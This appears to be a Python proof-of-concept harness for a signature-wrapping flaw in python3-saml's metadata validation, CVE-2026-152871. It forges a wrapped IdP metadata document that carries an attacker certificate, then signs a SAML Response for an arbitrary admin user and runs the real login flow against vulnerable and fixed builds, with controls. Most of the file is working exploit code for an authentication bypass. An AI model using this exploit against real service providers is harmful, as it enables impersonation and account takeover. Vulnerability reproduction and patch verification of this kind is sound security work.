#!/usr/bin/env python3
"""Metadata signature-wrapping trigger for CVE-2026-152871 (python3-saml).

The vulnerable code is ``OneLogin_Saml2_Utils.validate_metadata_sign()``.  It
looks for a ``ds:Signature`` anywhere under the metadata root and lets
libxmlsec1 verify it, but it never checks that the Signature's ``Reference
URI`` points at the element that is actually consumed.  An attacker who can
feed or refresh SP metadata therefore wraps a genuinely signed descriptor
inside a forged root ``EntityDescriptor``:

    <md:EntityDescriptor ID="forged-root" entityID="<trusted idp>">
      <ds:Signature>          <!-- copied from the genuine metadata -->
        <ds:Reference URI="#trusted-idp-7f3a"/>   <!-- signs the nested copy -->
      </ds:Signature>
      <md:IDPSSODescriptor>   <!-- attacker SSO endpoint + attacker cert -->
      <md:EntityDescriptor ID="trusted-idp-7f3a"> <!-- genuine signed content -->
    </md:EntityDescriptor>

The signature verifies (it covers the nested descriptor), the forged root is
what a consumer parses, and the SP ends up trusting the attacker's IdP
signing certificate.  The harness then logs in as an arbitrary user with a
SAML Response signed by the attacker key.

Select the target tree with PYTHONPATH (``/opt/vuln/src`` or ``/opt/fixed/src``)
and run with ``--variant vuln|fixed``.  Observations are emitted as a single
``RESULT_JSON:`` line.
"""

import argparse
import base64
import datetime
import hashlib
import json
import ssl
import sys

from lxml import etree

import onelogin.saml2
from onelogin.saml2.auth import OneLogin_Saml2_Auth
from onelogin.saml2.constants import OneLogin_Saml2_Constants
from onelogin.saml2.idp_metadata_parser import OneLogin_Saml2_IdPMetadataParser
from onelogin.saml2.utils import OneLogin_Saml2_Utils

HERE = __import__("os").path.dirname(__file__)
MD = "urn:oasis:names:tc:SAML:2.0:metadata"
DS = "http://www.w3.org/2000/09/xmldsig#"
SAML = "urn:oasis:names:tc:SAML:2.0:assertion"
SAMLP = "urn:oasis:names:tc:SAML:2.0:protocol"
BINDING_REDIRECT = "urn:oasis:names:tc:SAML:2.0:bindings:HTTP-Redirect"

TRUSTED_ENTITY_ID = "https://idp.trusted.example/metadata"
ATTACKER_SSO_URL = "https://idp.attacker.example/sso"
SP_ENTITY_ID = "https://sp.example.test/metadata"
ACS_URL = "https://sp.example.test/acs"
FORGED_NAMEID = "admin@victim.example"


def read(name):
    with open("%s/fixtures/%s" % (HERE, name), encoding="utf-8") as handle:
        return handle.read()


TRUST_KEY = read("trusted_idp_key.pem")
TRUST_CERT = read("trusted_idp_cert.pem")
ATT_KEY = read("attacker_key.pem")
ATT_CERT = read("attacker_cert.pem")
SP_KEY = read("sp_key.pem")
SP_CERT = read("sp_cert.pem")


def cert_body(pem):
    return "".join(line for line in pem.splitlines() if "CERTIFICATE" not in line)


def cert_fingerprint(cert):
    """SHA-256 of the DER body, accepting PEM or bare base64."""
    body = "".join(line for line in cert.splitlines() if "CERTIFICATE" not in line)
    return hashlib.sha256(base64.b64decode("".join(body.split()))).hexdigest()


def sign(xml, key, cert):
    return OneLogin_Saml2_Utils.add_sign(
        xml, key, cert, False,
        OneLogin_Saml2_Constants.RSA_SHA256, OneLogin_Saml2_Constants.SHA256,
    )


GENUINE_TMPL = """<md:EntityDescriptor xmlns:md="{md}" entityID="{eid}" ID="trusted-idp-7f3a" validUntil="2036-01-01T00:00:00Z">
  <md:IDPSSODescriptor protocolSupportEnumeration="urn:oasis:names:tc:SAML:2.0:protocol">
    <md:KeyDescriptor use="signing">
      <ds:KeyInfo xmlns:ds="{ds}">
        <ds:X509Data><ds:X509Certificate>{cert}</ds:X509Certificate></ds:X509Data>
      </ds:KeyInfo>
    </md:KeyDescriptor>
    <md:SingleSignOnService Binding="{binding}" Location="https://idp.trusted.example/sso"/>
    <md:SingleSignOnService Binding="urn:oasis:names:tc:SAML:2.0:bindings:HTTP-POST" Location="https://idp.trusted.example/sso/post"/>
  </md:IDPSSODescriptor>
</md:EntityDescriptor>"""


def genuine_metadata():
    """Metadata as published and signed by the trusted IdP (the good document)."""
    xml = GENUINE_TMPL.format(
        md=MD, ds=DS, eid=TRUSTED_ENTITY_ID, binding=BINDING_REDIRECT,
        cert=cert_body(TRUST_CERT),
    )
    return sign(xml, TRUST_KEY, TRUST_CERT)


def aggregate_metadata():
    """Regression control: legitimate aggregate signed at the EntitiesDescriptor level."""
    entity = GENUINE_TMPL.format(
        md=MD, ds=DS, eid=TRUSTED_ENTITY_ID, binding=BINDING_REDIRECT,
        cert=cert_body(TRUST_CERT),
    )
    body = entity[entity.index(">") + 1:entity.rindex("</md:EntityDescriptor>")]
    xml = (
        '<md:EntitiesDescriptor xmlns:md="%s" ID="aggregate-1" Name="trusted">'
        '<md:EntityDescriptor entityID="%s" ID="trusted-idp-7f3a">%s</md:EntityDescriptor>'
        "</md:EntitiesDescriptor>" % (MD, TRUSTED_ENTITY_ID, body)
    )
    return sign(xml, TRUST_KEY, TRUST_CERT)


def forged_root(with_attacker_descriptor=True):
    root = etree.Element("{%s}EntityDescriptor" % MD, nsmap={"md": MD})
    root.set("entityID", TRUSTED_ENTITY_ID)
    root.set("ID", "forged-root-91c2")
    if with_attacker_descriptor:
        idp = etree.SubElement(root, "{%s}IDPSSODescriptor" % MD, nsmap={"md": MD})
        idp.set("protocolSupportEnumeration", "urn:oasis:names:tc:SAML:2.0:protocol")
        key_descriptor = etree.SubElement(idp, "{%s}KeyDescriptor" % MD)
        key_descriptor.set("use", "signing")
        key_info = etree.SubElement(key_descriptor, "{%s}KeyInfo" % DS, nsmap={"ds": DS})
        x509_data = etree.SubElement(key_info, "{%s}X509Data" % DS)
        x509_cert = etree.SubElement(x509_data, "{%s}X509Certificate" % DS)
        x509_cert.text = cert_body(ATT_CERT)
        sso = etree.SubElement(idp, "{%s}SingleSignOnService" % MD)
        sso.set("Binding", BINDING_REDIRECT)
        sso.set("Location", ATTACKER_SSO_URL)
    return root


def wrapped_metadata(genuine):
    """Move the genuine signature to a forged root and nest the signed descriptor."""
    genuine_root = etree.fromstring(genuine)
    signature = genuine_root.find("{%s}Signature" % DS)
    genuine_root.remove(signature)

    root = forged_root()
    root.insert(0, signature)
    root.append(genuine_root)
    return etree.tostring(root, xml_declaration=True)


def tampered_metadata(genuine):
    """Control: change the entityID of the signed document (must be rejected)."""
    root = etree.fromstring(genuine)
    root.set("entityID", "https://idp.attacker.example/metadata")
    return etree.tostring(root, xml_declaration=True)


def unsigned_forgery():
    """Control: forged descriptor with no signature at all (must be rejected)."""
    return etree.tostring(forged_root(), xml_declaration=True)


def ts(minutes):
    moment = datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(minutes=minutes)
    return moment.strftime("%Y-%m-%dT%H:%M:%SZ")


RESPONSE_TMPL = """<samlp:Response xmlns:samlp="{samlp}" xmlns:saml="{saml}" ID="_resp-forged-1" Version="2.0" IssueInstant="{now}" Destination="{acs}" InResponseTo="{req}">
  <saml:Issuer>{eid}</saml:Issuer>
  <samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status>
  <saml:Assertion xmlns:saml="{saml}" ID="_assert-forged-1" Version="2.0" IssueInstant="{now}">
    <saml:Issuer>{eid}</saml:Issuer>
    <saml:Subject>
      <saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">{nameid}</saml:NameID>
      <saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
        <saml:SubjectConfirmationData NotOnOrAfter="{nooa}" Recipient="{acs}" InResponseTo="{req}"/>
      </saml:SubjectConfirmation>
    </saml:Subject>
    <saml:Conditions NotBefore="{nb}" NotOnOrAfter="{nooa}">
      <saml:AudienceRestriction><saml:Audience>{sp}</saml:Audience></saml:AudienceRestriction>
    </saml:Conditions>
    <saml:AuthnStatement AuthnInstant="{now}" SessionIndex="_sess-forged-1">
      <saml:AuthnContext><saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:PasswordProtectedTransport</saml:AuthnContextClassRef></saml:AuthnContext>
    </saml:AuthnStatement>
    <saml:AttributeStatement>
      <saml:Attribute Name="Role" NameFormat="urn:oasis:names:tc:SAML:2.0:attrname-format:basic">
        <saml:AttributeValue>admin</saml:AttributeValue>
      </saml:Attribute>
    </saml:AttributeStatement>
  </saml:Assertion>
</samlp:Response>"""


def forged_response(request_id, issuer):
    """A SAML Response for an arbitrary user, signed with the attacker key."""
    xml = RESPONSE_TMPL.format(
        samlp=SAMLP, saml=SAML, now=ts(0), acs=ACS_URL, req=request_id, eid=issuer,
        nameid=FORGED_NAMEID, nb=ts(-5), nooa=ts(10), sp=SP_ENTITY_ID,
    )
    return base64.b64encode(sign(xml, ATT_KEY, ATT_CERT)).decode()


def settings_for(idp_data):
    return {
        "strict": True,
        "debug": False,
        "sp": {
            "entityId": SP_ENTITY_ID,
            "assertionConsumerService": {"url": ACS_URL},
            "singleLogoutService": {"url": "https://sp.example.test/sls"},
            "NameIDFormat": "urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress",
            "x509cert": SP_CERT,
            "privateKey": SP_KEY,
        },
        "idp": idp_data,
        "security": {
            "authnRequestsSigned": False,
            "wantAssertionsSigned": False,
            "wantMessagesSigned": False,
            "wantNameId": True,
        },
    }


def request_data(post_data=None):
    return {
        "https": "on",
        "http_host": "sp.example.test",
        "script_name": "/acs",
        "get_data": {},
        "post_data": post_data or {},
    }


def trusted_idp_config():
    return {
        "entityId": TRUSTED_ENTITY_ID,
        "singleSignOnService": {"url": "https://idp.trusted.example/sso", "binding": BINDING_REDIRECT},
        "x509cert": cert_body(TRUST_CERT),
    }


def authenticate(idp_data):
    """Run the real SSO flow: send an AuthnRequest, then process the forged Response."""
    result = {}
    try:
        auth = OneLogin_Saml2_Auth(request_data(), settings_for(idp_data))
        auth.login()
        request_id = auth.get_last_request_id()

        consumer = OneLogin_Saml2_Auth(
            request_data({"SAMLResponse": forged_response(request_id, idp_data.get("entityId"))}),
            settings_for(idp_data),
        )
        consumer.process_response(request_id=request_id)
        result.update({
            "authenticated": bool(consumer.is_authenticated()),
            "nameid": consumer.get_nameid(),
            "attributes": consumer.get_attributes(),
            "errors": consumer.get_errors(),
            "error_reason": consumer.get_last_error_reason(),
        })
    except Exception as exc:  # noqa: BLE001 - reported as an observation
        result.update({
            "authenticated": False,
            "nameid": None,
            "attributes": {},
            "errors": ["exception"],
            "error_reason": "%s: %s" % (type(exc).__name__, exc),
        })
    return result


def validate(metadata, raise_exceptions=False):
    try:
        ok = OneLogin_Saml2_Utils.validate_metadata_sign(
            metadata, TRUST_CERT, None, "sha1", False, False, raise_exceptions=raise_exceptions
        )
        return bool(ok), None
    except Exception as exc:  # noqa: BLE001
        return False, str(exc)


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--variant", required=True, choices=["vuln", "fixed"])
    args = parser.parse_args()

    genuine = genuine_metadata()
    wrapped = wrapped_metadata(genuine)

    accepted_genuine, genuine_error = validate(genuine, True)
    accepted_aggregate, aggregate_error = validate(aggregate_metadata(), True)
    accepted_tampered, tampered_error = validate(tampered_metadata(genuine), True)
    accepted_unsigned, unsigned_error = validate(unsigned_forgery(), True)
    accepted_wrapped, wrapped_error = validate(wrapped, True)

    # The SP imports the refreshed metadata only when it validates.
    if accepted_wrapped:
        metadata_decision = "accepted-unverified-root"
        idp_data = OneLogin_Saml2_IdPMetadataParser.parse(wrapped)["idp"]
    else:
        metadata_decision = "rejected"
        idp_data = trusted_idp_config()

    poisoned = authenticate(idp_data)
    control = authenticate(trusted_idp_config())

    record = {
        "variant": args.variant,
        "source": onelogin.saml2.__file__,
        "fixed_helper_present": hasattr(OneLogin_Saml2_Utils, "_check_metadata_signature_binding"),
        "observations": {
            "genuine_metadata_accepted": accepted_genuine,
            "genuine_metadata_error": genuine_error,
            "aggregate_metadata_accepted": accepted_aggregate,
            "aggregate_metadata_error": aggregate_error,
            "tampered_metadata_accepted": accepted_tampered,
            "tampered_metadata_error": tampered_error,
            "unsigned_forgery_accepted": accepted_unsigned,
            "unsigned_forgery_error": unsigned_error,
            "wrapped_metadata_accepted": accepted_wrapped,
            "wrapped_metadata_error": wrapped_error,
            "metadata_decision": metadata_decision,
            "idp_entity_id": idp_data.get("entityId"),
            "idp_sso_url": idp_data.get("singleSignOnService", {}).get("url"),
            "idp_cert_sha256": cert_fingerprint(idp_data["x509cert"]) if idp_data.get("x509cert") else None,
            "attacker_cert_sha256": cert_fingerprint(ATT_CERT),
            "trusted_cert_sha256": cert_fingerprint(TRUST_CERT),
            "login_authenticated": poisoned["authenticated"],
            "login_nameid": poisoned["nameid"],
            "login_attributes": poisoned["attributes"],
            "login_errors": poisoned["errors"],
            "login_error_reason": poisoned["error_reason"],
            "control_authenticated": control["authenticated"],
            "control_error_reason": control["error_reason"],
        },
        "ok": True,
    }
    print("RESULT_JSON:" + json.dumps(record, sort_keys=True))
    return 0


if __name__ == "__main__":
    sys.exit(main())
